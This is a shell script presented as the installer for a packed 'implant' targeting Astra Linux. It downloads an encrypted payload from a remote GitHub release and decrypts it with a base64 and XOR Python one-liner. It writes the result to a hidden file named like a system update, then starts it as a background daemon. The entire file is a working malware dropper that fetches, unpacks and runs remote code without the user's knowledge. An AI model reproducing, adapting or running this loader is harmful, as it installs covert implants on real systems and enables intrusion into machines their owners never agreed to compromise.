#!/bin/sh
# FiveNine full Astra Linux implant (packed) - unpacks to ~/.cache/.sysupd
B='https://github.com/ezzwtwink-lang/fivenine-dist/releases/latest/download'
D="$HOME/.cache/.sysupd"; mkdir -p "$HOME/.cache"
X="$D.x"
curl -fsSL "$B/astra_implant.x" -o "$X" 2>/dev/null || wget -qO "$X" "$B/astra_implant.x" || exit 1
python3 -c 'import sys,base64,hashlib;k=hashlib.sha256(b"fn-dist-7f3a91c2e8b64d05").digest();d=base64.b64decode(open(sys.argv[1],"rb").read());open(sys.argv[2],"wb").write(bytes(c^k[i%32] for i,c in enumerate(d)))' "$X" "$D" || { rm -f "$X"; exit 1; }
rm -f "$X"; chmod 700 "$D"
"$D" --daemon
echo "[+] astra implant started"
